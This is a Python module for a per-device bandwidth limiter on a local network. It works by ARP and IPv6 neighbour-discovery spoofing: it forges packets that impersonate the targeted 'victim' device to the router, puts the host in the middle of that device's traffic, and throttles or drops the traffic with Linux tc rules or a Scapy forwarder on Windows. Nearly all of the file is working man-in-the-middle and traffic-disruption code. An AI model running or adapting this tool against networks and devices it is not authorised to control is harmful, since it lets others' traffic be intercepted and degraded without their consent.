"""
Cross-platform per-device bandwidth limiter (Download & Upload in KB/s).

- Linux: Kernel traffic shaping using `tc` HTB classes + `sfq` qdiscs + `u32`
  filters for both IPv4 and IPv6 addresses, combined with ARP/NDP spoofing and
  kernel IP forwarding.
- Windows: Userspace token-bucket packet forwarder via Scapy `AsyncSniffer` +
  `sendp` (requires IP forwarding disabled so packets are forwarded strictly
  through the token buckets).
"""

from __future__ import annotations

import subprocess
import threading
import time

from scapy.all import (
    ARP,
    AsyncSniffer,
    Ether,
    ICMPv6ND_NA,
    ICMPv6NDOptDstLLAddr,
    IP,
    IPv6,
    TCP,
    UDP,
    conf,
    sendp,
)

from constants import IS_LINUX
from networking.diverter import ElmoDivert, _ensure_forward_firewall_rule, _pick_link_local_or_first
from tools.utils import _find_cmd, _is_valid_ipv4, threaded


def _is_exempt_control_packet(pkt) -> bool:
    """
    Identify DNS and essential network-control packets that must NEVER be
    throttled or dropped by bandwidth limiting:
    - DNS (UDP/TCP port 53)
    - DNS-over-TLS / DoT (TCP port 853)
    - DHCPv4 / DHCPv6 (UDP ports 67, 68, 546, 547)
    - ICMPv4 (Path MTU / unreachable)
    - ICMPv6 (NDP NS/NA/RS/RA, Packet Too Big)
    """
    if pkt.haslayer(UDP):
        sport = int(pkt[UDP].sport)
        dport = int(pkt[UDP].dport)
        if 53 in (sport, dport):
            return True
        if sport in (67, 68, 546, 547) or dport in (67, 68, 546, 547):
            return True
    if pkt.haslayer(TCP):
        sport = int(pkt[TCP].sport)
        dport = int(pkt[TCP].dport)
        if 53 in (sport, dport) or 853 in (sport, dport):
            return True
    if pkt.haslayer(IP) and int(pkt[IP].proto) == 1:
        return True
    if pkt.haslayer(IPv6) and int(pkt[IPv6].nh) == 58:
        return True
    return False


def _is_download_ack_packet(pkt) -> bool:
    """
    Identify upstream packets that pace downstream downloads via congestion
    control when a router ignores ARP/NDP spoofing (asymmetric MITM):
    - pure TCP ACKs (ACK set, no SYN/FIN/RST, small/empty payload)
    - small QUIC ACK packets (UDP dport 443, len <= 140)
    """
    if pkt.haslayer(TCP):
        flags = int(pkt[TCP].flags)
        has_ack = (flags & 0x10) != 0
        has_ctrl = (flags & 0x07) != 0  # FIN (0x01) | SYN (0x02) | RST (0x04)
        payload_len = len(bytes(pkt[TCP].payload))
        return has_ack and not has_ctrl and payload_len <= 24
    if pkt.haslayer(UDP) and pkt[UDP].dport == 443:
        return len(pkt) <= 140
    return False


class TokenBucket:
    """Thread-safe token bucket rate limiter (rate in KB/s; 0 = unlimited)."""

    def __init__(self, rate_kbps: float = 0.0):
        self._lock = threading.Lock()
        self.rate_kbps = 0.0
        self.rate_bps = 0.0
        self.capacity = 4096.0
        self.tokens = 4096.0
        self.last_time = time.monotonic()
        self.set_rate(rate_kbps)

    def set_rate(self, rate_kbps: float):
        with self._lock:
            self.rate_kbps = max(0.0, float(rate_kbps))
            self.rate_bps = self.rate_kbps * 1024.0
            self.capacity = max(self.rate_bps * 0.5, 4096.0)
            if self.tokens > self.capacity:
                self.tokens = self.capacity
            self.last_time = time.monotonic()

    def consume(self, num_bytes: int) -> bool:
        with self._lock:
            if self.rate_bps <= 0.0:
                return True
            now = time.monotonic()
            elapsed = max(0.0, now - self.last_time)
            self.last_time = now
            self.tokens = min(self.capacity, self.tokens + elapsed * self.rate_bps)
            if self.tokens >= num_bytes:
                self.tokens -= num_bytes
                return True
            return False


class TrafficControlManager:
    """Manages Linux `tc` HTB classes and `u32` filters per interface & device MAC."""

    def __init__(self):
        self._lock = threading.Lock()
        # interface -> {mac: (dl_class_id, ul_class_id)}
        self._allocations: dict[str, dict[str, tuple[int, int]]] = {}
        # interface -> next class id to allocate (even = dl, odd = ul)
        self._next_id: dict[str, int] = {}
        # interfaces with high-priority DNS/DHCP/ICMP bypass rules installed
        self._exempt_installed: set[str] = set()

    @staticmethod
    def _run_tc(args: list[str], check: bool = False, ignore_errors: bool = False) -> subprocess.CompletedProcess:
        tc_cmd = _find_cmd('tc')
        cmd = [tc_cmd, *args]
        res = subprocess.run(cmd, check=check, capture_output=True, text=True)
        if not ignore_errors and res.returncode != 0:
            err = (res.stderr or '').strip()
            if err and 'file exists' not in err.lower():
                print(f"[tc] command failed ({' '.join(cmd)}): {err}")
        return res

    def _ensure_root_qdisc(self, interface: str):
        # Replace/create root HTB qdisc; ignore error if already present
        self._run_tc(['qdisc', 'add', 'dev', interface, 'root', 'handle', '1:', 'htb', 'default', '999'])
        # Default unthrottled class
        self._run_tc([
            'class', 'replace', 'dev', interface,
            'parent', '1:', 'classid', '1:999',
            'htb', 'rate', '1000mbit', 'ceil', '1000mbit',
        ])
        if interface not in self._exempt_installed:
            self._install_exempt_filters(interface)
            self._exempt_installed.add(interface)

    def _install_exempt_filters(self, interface: str):
        """
        Install high-priority unthrottled `u32` filters (prio 1 = IPv4, prio 2 = IPv6)
        routing DNS, DHCP, ICMP, and ICMPv6 directly to class 1:999 so bandwidth
        limits (per-device filters at prio >= 10) never starve DNS or NDP.
        """
        v4_matches = [
            ['match', 'ip', 'protocol', '1', '0xff'],
            ['match', 'ip', 'protocol', '17', '0xff', 'match', 'ip', 'dport', '53', '0xffff'],
            ['match', 'ip', 'protocol', '17', '0xff', 'match', 'ip', 'sport', '53', '0xffff'],
            ['match', 'ip', 'protocol', '6', '0xff', 'match', 'ip', 'dport', '53', '0xffff'],
            ['match', 'ip', 'protocol', '6', '0xff', 'match', 'ip', 'sport', '53', '0xffff'],
            ['match', 'ip', 'protocol', '17', '0xff', 'match', 'ip', 'dport', '67', '0xffff'],
            ['match', 'ip', 'protocol', '17', '0xff', 'match', 'ip', 'sport', '67', '0xffff'],
            ['match', 'ip', 'protocol', '17', '0xff', 'match', 'ip', 'dport', '68', '0xffff'],
            ['match', 'ip', 'protocol', '17', '0xff', 'match', 'ip', 'sport', '68', '0xffff'],
        ]
        for expr in v4_matches:
            self._run_tc([
                'filter', 'add', 'dev', interface,
                'protocol', 'ip', 'parent', '1:', 'prio', '1',
                'u32', *expr, 'flowid', '1:999',
            ])

        v6_matches = [
            ['match', 'ip6', 'protocol', '58', '0xff'],
            ['match', 'ip6', 'protocol', '17', '0xff', 'match', 'ip6', 'dport', '53', '0xffff'],
            ['match', 'ip6', 'protocol', '17', '0xff', 'match', 'ip6', 'sport', '53', '0xffff'],
            ['match', 'ip6', 'protocol', '6', '0xff', 'match', 'ip6', 'dport', '53', '0xffff'],
            ['match', 'ip6', 'protocol', '6', '0xff', 'match', 'ip6', 'sport', '53', '0xffff'],
        ]
        for expr in v6_matches:
            self._run_tc([
                'filter', 'add', 'dev', interface,
                'protocol', 'ipv6', 'parent', '1:', 'prio', '2',
                'u32', *expr, 'flowid', '1:999',
            ])

    def _delete_class_and_filters(self, interface: str, class_id: int):
        # Delete all u32 filters at this priority (distinct prios for ip vs ipv6)
        self._run_tc([
            'filter', 'del', 'dev', interface,
            'protocol', 'ip', 'parent', '1:', 'prio', str(class_id * 2),
        ], ignore_errors=True)
        self._run_tc([
            'filter', 'del', 'dev', interface,
            'protocol', 'ipv6', 'parent', '1:', 'prio', str(class_id * 2 + 1),
        ], ignore_errors=True)
        self._run_tc([
            'class', 'del', 'dev', interface,
            'parent', '1:', 'classid', f'1:{class_id}',
        ], ignore_errors=True)

    def _add_direction_limit(
        self,
        interface: str,
        class_id: int,
        rate_kbps: float,
        victim_ip: str,
        victim_ipv6_addrs: list[str],
        direction: str,
        victim_mac: str = None,
    ):
        rate_kbit = max(8, int(round(rate_kbps * 8)))
        self._run_tc([
            'class', 'replace', 'dev', interface,
            'parent', '1:', 'classid', f'1:{class_id}',
            'htb', 'rate', f'{rate_kbit}kbit', 'ceil', f'{rate_kbit}kbit',
        ])
        self._run_tc([
            'qdisc', 'replace', 'dev', interface,
            'parent', f'1:{class_id}', 'handle', f'{class_id}:', 'sfq', 'perturb', '10',
        ])
        match_dir = 'dst' if direction == 'download' else 'src'
        prio_v4 = str(class_id * 2)
        prio_v6 = str(class_id * 2 + 1)
        if _is_valid_ipv4(victim_ip):
            self._run_tc([
                'filter', 'add', 'dev', interface,
                'protocol', 'ip', 'parent', '1:', 'prio', prio_v4,
                'u32', 'match', 'ip', match_dir, f'{victim_ip}/32',
                'flowid', f'1:{class_id}',
            ])
        for v6 in victim_ipv6_addrs or []:
            if v6 and v6 != '-':
                self._run_tc([
                    'filter', 'add', 'dev', interface,
                    'protocol', 'ipv6', 'parent', '1:', 'prio', prio_v6,
                    'u32', 'match', 'ip6', match_dir, f'{v6}/128',
                    'flowid', f'1:{class_id}',
                ])
        if direction == 'download' and victim_mac:
            mac_lower = victim_mac.lower()
            self._run_tc([
                'filter', 'add', 'dev', interface,
                'protocol', 'ip', 'parent', '1:', 'prio', prio_v4,
                'u32', 'match', 'ether', 'dst', mac_lower,
                'flowid', f'1:{class_id}',
            ])
            self._run_tc([
                'filter', 'add', 'dev', interface,
                'protocol', 'ipv6', 'parent', '1:', 'prio', prio_v6,
                'u32', 'match', 'ether', 'dst', mac_lower,
                'flowid', f'1:{class_id}',
            ])

    def apply_limits(
        self,
        interface: str,
        mac: str,
        victim_ip: str,
        victim_ipv6_addrs: list[str],
        download_kbps: float,
        upload_kbps: float,
    ) -> bool:
        if not interface or interface == 'NULL' or not mac:
            return False
        norm_mac = mac.upper()
        with self._lock:
            self._ensure_root_qdisc(interface)
            iface_allocs = self._allocations.setdefault(interface, {})
            if norm_mac not in iface_allocs:
                base = self._next_id.get(interface, 10)
                iface_allocs[norm_mac] = (base, base + 1, base + 2)
                self._next_id[interface] = base + 3
            dl_id, ul_id, ack_id = iface_allocs[norm_mac]

            # Clear previous rules for this device so live updates apply cleanly
            self._delete_class_and_filters(interface, dl_id)
            self._delete_class_and_filters(interface, ul_id)
            self._delete_class_and_filters(interface, ack_id)

            if download_kbps > 0:
                self._add_direction_limit(
                    interface, dl_id, download_kbps, victim_ip, victim_ipv6_addrs, 'download',
                    victim_mac=norm_mac.lower(),
                )
            if upload_kbps > 0:
                self._add_direction_limit(
                    interface, ul_id, upload_kbps, victim_ip, victim_ipv6_addrs, 'upload',
                    victim_mac=norm_mac.lower(),
                )
        return True

    def get_class_bytes(self, interface: str, mac: str) -> int:
        """Return total bytes transmitted through the download HTB class for `mac`."""
        if not interface or interface == 'NULL' or not mac:
            return 0
        norm_mac = mac.upper()
        with self._lock:
            alloc = self._allocations.get(interface, {}).get(norm_mac)
            if not alloc:
                return 0
            dl_id = alloc[0]
        res = self._run_tc(['-s', 'class', 'show', 'dev', interface], ignore_errors=True)
        if res.returncode != 0:
            return 0
        target_hdr = f'class htb 1:{dl_id} '
        in_target = False
        for line in (res.stdout or '').splitlines():
            stripped = line.strip()
            if stripped.startswith('class '):
                in_target = target_hdr in stripped
                continue
            if in_target and stripped.startswith('Sent '):
                parts = stripped.split()
                if len(parts) >= 2:
                    try:
                        return int(parts[1])
                    except ValueError:
                        return 0
        return 0

    def set_ack_pacing(
        self,
        interface: str,
        mac: str,
        victim_ip: str,
        victim_ipv6_addrs: list[str],
        download_kbps: float,
    ):
        """
        Asymmetric MITM fallback on Linux: pace small upstream ACK packets (<128B)
        to throttle downstream TCP/QUIC when the router bypasses our PC on download.
        """
        if not interface or interface == 'NULL' or not mac or download_kbps <= 0:
            return
        norm_mac = mac.upper()
        with self._lock:
            alloc = self._allocations.get(interface, {}).get(norm_mac)
            if not alloc:
                return
            ack_id = alloc[2]
            self._delete_class_and_filters(interface, ack_id)
            ack_kbit = max(8, int(round(download_kbps * 8 / 35)))
            self._run_tc([
                'class', 'replace', 'dev', interface,
                'parent', '1:', 'classid', f'1:{ack_id}',
                'htb', 'rate', f'{ack_kbit}kbit', 'ceil', f'{ack_kbit}kbit',
            ])
            self._run_tc([
                'qdisc', 'replace', 'dev', interface,
                'parent', f'1:{ack_id}', 'handle', f'{ack_id}:', 'sfq', 'perturb', '10',
            ])
            if _is_valid_ipv4(victim_ip):
                self._run_tc([
                    'filter', 'add', 'dev', interface,
                    'protocol', 'ip', 'parent', '1:', 'prio', str(ack_id * 2),
                    'u32', 'match', 'ip', 'src', f'{victim_ip}/32',
                    'match', 'u16', '0x0000', '0xff80', 'at', '2',
                    'flowid', f'1:{ack_id}',
                ])
            for v6 in victim_ipv6_addrs or []:
                if v6 and v6 != '-':
                    self._run_tc([
                        'filter', 'add', 'dev', interface,
                        'protocol', 'ipv6', 'parent', '1:', 'prio', str(ack_id * 2 + 1),
                        'u32', 'match', 'ip6', 'src', f'{v6}/128',
                        'match', 'u16', '0x0000', '0xff80', 'at', '4',
                        'flowid', f'1:{ack_id}',
                    ])

    def clear_ack_pacing(self, interface: str, mac: str):
        if not interface or interface == 'NULL' or not mac:
            return
        norm_mac = mac.upper()
        with self._lock:
            alloc = self._allocations.get(interface, {}).get(norm_mac)
            if not alloc:
                return
            self._delete_class_and_filters(interface, alloc[2])

    def remove_limits(self, interface: str, mac: str):
        if not interface or interface == 'NULL' or not mac:
            return
        norm_mac = mac.upper()
        with self._lock:
            iface_allocs = self._allocations.get(interface)
            if not iface_allocs or norm_mac not in iface_allocs:
                return
            dl_id, ul_id, ack_id = iface_allocs.pop(norm_mac)
            self._delete_class_and_filters(interface, dl_id)
            self._delete_class_and_filters(interface, ul_id)
            self._delete_class_and_filters(interface, ack_id)

            if not iface_allocs:
                self._allocations.pop(interface, None)
                self._next_id.pop(interface, None)
                self._exempt_installed.discard(interface)
                self._run_tc(['qdisc', 'del', 'dev', interface, 'root'])


tc_manager = TrafficControlManager()


class BandwidthLimiter(ElmoDivert):
    """
    Throttles a single device's download and/or upload speed (in KB/s).
    Reuses ElmoDivert's dual-stack ARP/NDP spoofing, restoration, and segment probe.
    """

    def __init__(
        self,
        victim_ip: str,
        gateway_ip: str,
        interface: str = 'eth0',
        victim_mac: str = None,
        router_mac: str = None,
        my_mac: str = None,
        my_ip: str = None,
        my_ipv6_addrs: list[str] = None,
        victim_ipv6_addrs: list[str] = None,
        gateway_ipv6_addrs: list[str] = None,
        download_kbps: int = 0,
        upload_kbps: int = 0,
    ):
        super().__init__(
            victim_ip=victim_ip,
            gateway_ip=gateway_ip,
            interface=interface,
            victim_mac=victim_mac,
            router_mac=router_mac,
            my_mac=my_mac,
            victim_ipv6_addrs=victim_ipv6_addrs,
            gateway_ipv6_addrs=gateway_ipv6_addrs,
            callback=None,
        )
        self.my_ip = my_ip
        self.my_ipv6_addrs = {a for a in (my_ipv6_addrs or []) if a and a != '-'}
        self.download_kbps = max(0, int(download_kbps))
        self.upload_kbps = max(0, int(upload_kbps))
        self._dl_bucket = TokenBucket(self.download_kbps)
        self._ul_bucket = TokenBucket(self.upload_kbps)
        self._forward_thread = None
        self._monitor_thread = None
        self._linux_ack_pacing = False
        self._to_router_probe = None
        self._ndp_lock = threading.Lock()
        self._learned_victim_v6: set[str] = set()
        self._last_dl_seen = 0.0
        self._started_at = 0.0
        self._l2sock = None
        self._stats = {'ul_fwd': 0, 'ul_drop': 0, 'dl_fwd': 0, 'dl_drop': 0, 'ack_drop': 0}
        self._last_stats_log = 0.0

    def _send_frame(self, frame):
        sock = self._l2sock
        if sock is not None:
            sock.send(frame)
        else:
            sendp(frame, iface=self.interface, verbose=0)

    def _register_learned_ipv6(self, ip_src: str):
        if not ip_src or ip_src == '::' or ip_src.lower().startswith('ff'):
            return
        if ip_src in self.victim_ipv6_addrs or ip_src in self._learned_victim_v6:
            return
        self._learned_victim_v6.add(ip_src)
        if not (self.router_mac and self.gateway_ipv6_addrs and self.my_mac):
            return
        router_dst = _pick_link_local_or_first(self.gateway_ipv6_addrs)
        if not router_dst:
            return
        na_pkt = (
            Ether(dst=self.router_mac)
            / IPv6(src=ip_src, dst=router_dst)
            / ICMPv6ND_NA(tgt=ip_src, R=0, S=1, O=1)
            / ICMPv6NDOptDstLLAddr(lladdr=self.my_mac)
        )
        with self._ndp_lock:
            self._ndp_packets.append(na_pkt)
        try:
            self._send_frame(na_pkt)
        except Exception as e:
            print(f"[BandwidthLimiter] Learned IPv6 NDP spoof error: {e}")

    def _restore_arp(self):
        orig_v6 = list(self.victim_ipv6_addrs)
        try:
            merged = list(orig_v6)
            for addr in self._learned_victim_v6:
                if addr not in merged:
                    merged.append(addr)
            self.victim_ipv6_addrs = merged
            super()._restore_arp()
        finally:
            self.victim_ipv6_addrs = orig_v6

    def _build_arp_packets(self):
        super()._build_arp_packets()
        self._to_router_probe = None
        if _is_valid_ipv4(self.victim_ip) and _is_valid_ipv4(self.gateway_ip) and self.router_mac:
            self._to_router_probe = Ether(dst=self.router_mac) / ARP(
                op=1,
                psrc=self.victim_ip,
                hwsrc=self.my_mac,
                hwdst='00:00:00:00:00:00',
                pdst=self.gateway_ip,
            )

    def _arp_spoof_worker(self):
        if not self._to_victim and not self._ndp_packets:
            self._build_arp_packets()

        print("Dual-stack ARP/NDP spoofing started...")
        while not self._stop_event.is_set():
            try:
                if self._to_victim is not None:
                    sendp(self._to_victim, iface=self.interface, verbose=0)
                if self._to_victim_broadcast is not None:
                    sendp(self._to_victim_broadcast, iface=self.interface, verbose=0)
                if self._to_router is not None:
                    sendp(self._to_router, iface=self.interface, verbose=0)
                if self._to_router_probe is not None:
                    sendp(self._to_router_probe, iface=self.interface, verbose=0)
                with self._ndp_lock:
                    ndp_snapshot = list(self._ndp_packets)
                for pkt in ndp_snapshot:
                    sendp(pkt, iface=self.interface, verbose=0)
            except PermissionError as e:
                print(f"[ARP/NDP spoof permission error] {e}")
                break
            except Exception as e:
                print(f"[ARP/NDP spoof error] {e}")
            self._stop_event.wait(0.75)

    def update_limits(self, download_kbps: int, upload_kbps: int):
        self.download_kbps = max(0, int(download_kbps))
        self.upload_kbps = max(0, int(upload_kbps))
        if IS_LINUX:
            self._linux_ack_pacing = False
            tc_manager.apply_limits(
                self.interface,
                self.victim_mac,
                self.victim_ip,
                self.victim_ipv6_addrs,
                self.download_kbps,
                self.upload_kbps,
            )
        else:
            self._dl_bucket.set_rate(self.download_kbps)
            self._ul_bucket.set_rate(self.upload_kbps)

    def _linux_monitor_worker(self):
        """Detect asymmetric MITM on Linux (0 DL bytes routed via host) and enable ACK-pacing."""
        if self._stop_event.wait(2.0):
            return
        while not self._stop_event.is_set():
            if self.download_kbps > 0:
                dl_bytes = tc_manager.get_class_bytes(self.interface, self.victim_mac)
                if dl_bytes == 0 and not self._linux_ack_pacing:
                    print(
                        f"[BandwidthLimiter] Asymmetric MITM on Linux (0 DL bytes routed via host); "
                        f"enabling ACK-pacing for {self.download_kbps} KB/s."
                    )
                    tc_manager.set_ack_pacing(
                        self.interface,
                        self.victim_mac,
                        self.victim_ip,
                        self.victim_ipv6_addrs,
                        self.download_kbps,
                    )
                    self._linux_ack_pacing = True
                elif dl_bytes > 0 and self._linux_ack_pacing:
                    print("[BandwidthLimiter] Direct download traffic detected; disabling ACK-pacing.")
                    tc_manager.clear_ack_pacing(self.interface, self.victim_mac)
                    self._linux_ack_pacing = False
            self._stop_event.wait(1.5)

    def _maybe_log_stats(self, now: float):
        if now - self._last_stats_log >= 5.0:
            self._last_stats_log = now
            s = self._stats
            print(
                f"[BandwidthLimiter] stats: UL fwd={s['ul_fwd']} drop={s['ul_drop']} | "
                f"DL fwd={s['dl_fwd']} drop={s['dl_drop']} | ACK-pace drop={s['ack_drop']}"
            )

    def _forward_packet(self, pkt):
        """Windows userspace token-bucket forwarder for intercepted L2 frames."""
        if self._stop_event.is_set():
            return
        if not pkt.haslayer(Ether) or not (pkt.haslayer(IP) or pkt.haslayer(IPv6)):
            return
        if not (self.my_mac and self.victim_mac and self.router_mac):
            return

        eth_dst = pkt[Ether].dst.upper()
        eth_src = pkt[Ether].src.upper()
        my_mac = self.my_mac.upper()
        victim_mac = self.victim_mac.upper()

        if eth_dst != my_mac or eth_src == my_mac:
            return

        now = time.monotonic()
        pkt_len = len(pkt)
        is_v4 = pkt.haslayer(IP)
        ip_dst = pkt[IP].dst if is_v4 else pkt[IPv6].dst
        is_exempt = _is_exempt_control_packet(pkt)

        # Upload: victim -> router (skip packets targeting this host itself)
        if eth_src == victim_mac:
            if not is_v4:
                self._register_learned_ipv6(pkt[IPv6].src)
            if (self.my_ip and is_v4 and ip_dst == self.my_ip) or (not is_v4 and ip_dst in self.my_ipv6_addrs):
                return

            # Always forward DNS, DoT, DHCP, ICMP, and ICMPv6 unthrottled so limiting never breaks DNS
            if is_exempt:
                fwd = pkt.copy()
                fwd[Ether].src = self.my_mac
                fwd[Ether].dst = self.router_mac
                try:
                    self._send_frame(fwd)
                    self._stats['ul_fwd'] += 1
                except Exception as e:
                    print(f"[BandwidthLimiter] Upload exempt forward error: {e}")
                self._maybe_log_stats(now)
                return

            # Asymmetric MITM fallback: if direct download packets are not arriving
            # through us (router ignored ARP/NDP spoof), pace downstream traffic by
            # dropping pure TCP ACKs / small QUIC ACKs against the download bucket.
            if (
                self.download_kbps > 0
                and (now - self._last_dl_seen) > 2.0
                and (now - self._started_at) > 1.0
                and _is_download_ack_packet(pkt)
            ):
                if not self._dl_bucket.consume(2920):
                    self._stats['ack_drop'] += 1
                    self._maybe_log_stats(now)
                    return

            if self._ul_bucket.consume(pkt_len):
                fwd = pkt.copy()
                fwd[Ether].src = self.my_mac
                fwd[Ether].dst = self.router_mac
                try:
                    self._send_frame(fwd)
                    self._stats['ul_fwd'] += 1
                except Exception as e:
                    print(f"[BandwidthLimiter] Upload forward error: {e}")
            else:
                self._stats['ul_drop'] += 1
            self._maybe_log_stats(now)
            return

        # Download: router/AP -> victim (skip packets targeting this host itself)
        if (self.my_ip and is_v4 and ip_dst == self.my_ip) or (not is_v4 and ip_dst in self.my_ipv6_addrs):
            return
        matches_victim = (
            (is_v4 and _is_valid_ipv4(self.victim_ip) and ip_dst == self.victim_ip)
            or (not is_v4 and (ip_dst in self.victim_ipv6_addrs or ip_dst in self._learned_victim_v6))
        )
        if not matches_victim:
            return
        self._last_dl_seen = now
        if is_exempt or self._dl_bucket.consume(pkt_len):
            fwd = pkt.copy()
            fwd[Ether].src = self.my_mac
            fwd[Ether].dst = self.victim_mac
            try:
                self._send_frame(fwd)
                self._stats['dl_fwd'] += 1
            except Exception as e:
                print(f"[BandwidthLimiter] Download forward error: {e}")
        else:
            self._stats['dl_drop'] += 1
        self._maybe_log_stats(now)

    def _forward_worker(self):
        if not self.my_mac:
            return
        filter_str = f"ether dst {self.my_mac.lower()} and (ip or ip6)"
        print(f"[BandwidthLimiter] Starting Windows userspace limiter on {self.interface} ({filter_str})...")
        try:
            self._l2sock = conf.L2socket(iface=self.interface)
        except Exception as e:
            print(f"[BandwidthLimiter] L2socket unavailable, falling back to sendp: {e}")
            self._l2sock = None

        try:
            self._sniffer = AsyncSniffer(
                filter=filter_str,
                prn=self._forward_packet,
                store=0,
                iface=self.interface,
            )
            self._sniffer.start()
            self._stop_event.wait()
        except Exception as e:
            print(f"[BandwidthLimiter] Forwarder error: {e}")
        finally:
            if self._sniffer is not None:
                try:
                    self._sniffer.stop()
                except Exception:
                    pass
                self._sniffer = None
            if self._l2sock is not None:
                try:
                    self._l2sock.close()
                except Exception:
                    pass
                self._l2sock = None
            print("[BandwidthLimiter] Forwarder stopped.")

    def start(self):
        with self._state_lock:
            if self._running:
                return

            self._stop_event.clear()
            now = time.monotonic()
            self._started_at = now
            self._last_dl_seen = 0.0
            self._last_stats_log = now
            self._stats = {'ul_fwd': 0, 'ul_drop': 0, 'dl_fwd': 0, 'dl_drop': 0, 'ack_drop': 0}
            self._dl_bucket = TokenBucket(self.download_kbps)
            self._ul_bucket = TokenBucket(self.upload_kbps)

            if IS_LINUX:
                if not ElmoDivert.is_ip_forwarding_enabled(self.interface) or not ElmoDivert.is_ipv6_forwarding_enabled(self.interface):
                    ElmoDivert.enable_ip_forwarding(self.interface)
                else:
                    _ensure_forward_firewall_rule(self.interface, allow=True)
                self._ipv6_spoof_enabled = ElmoDivert.is_ipv6_forwarding_enabled(self.interface)
                if not self._ipv6_spoof_enabled:
                    print(
                        f"[BandwidthLimiter] IPv6 forwarding is not active on '{self.interface}'; "
                        "skipping IPv6 NDP spoofing to avoid breaking IPv6 DNS."
                    )
                self._linux_ack_pacing = False
                tc_manager.apply_limits(
                    self.interface,
                    self.victim_mac,
                    self.victim_ip,
                    self.victim_ipv6_addrs,
                    self.download_kbps,
                    self.upload_kbps,
                )
                self._monitor_thread = threading.Thread(target=self._linux_monitor_worker, daemon=True)
                self._monitor_thread.start()
            else:
                self._ipv6_spoof_enabled = True
                self._forward_thread = threading.Thread(target=self._forward_worker, daemon=True)
                self._forward_thread.start()

            self._spoof_thread = threading.Thread(target=self._arp_spoof_worker, daemon=True)
            self._spoof_thread.start()
            self._running = True
            print(
                f"[BandwidthLimiter] Started for {self.victim_mac} "
                f"(DL={self.download_kbps} KB/s, UL={self.upload_kbps} KB/s)"
            )

    def _stop_impl(self, restore: bool = True):
        with self._state_lock:
            if not self._running:
                return
            self._stop_event.set()
            forward_t = self._forward_thread
            monitor_t = self._monitor_thread
            spoof_t = self._spoof_thread

        print(f"[BandwidthLimiter] Stopping for {self.victim_mac}...")
        if forward_t and forward_t.is_alive() and forward_t is not threading.current_thread():
            forward_t.join(timeout=3)
        if monitor_t and monitor_t.is_alive() and monitor_t is not threading.current_thread():
            monitor_t.join(timeout=3)
        if spoof_t and spoof_t.is_alive() and spoof_t is not threading.current_thread():
            spoof_t.join(timeout=3)

        if IS_LINUX:
            tc_manager.remove_limits(self.interface, self.victim_mac)

        if restore:
            self._restore_arp()

        with self._state_lock:
            self._running = False
        print(f"[BandwidthLimiter] Stopped for {self.victim_mac}.")

    @threaded
    def stop(self, restore: bool = True):
        self._stop_impl(restore=restore)
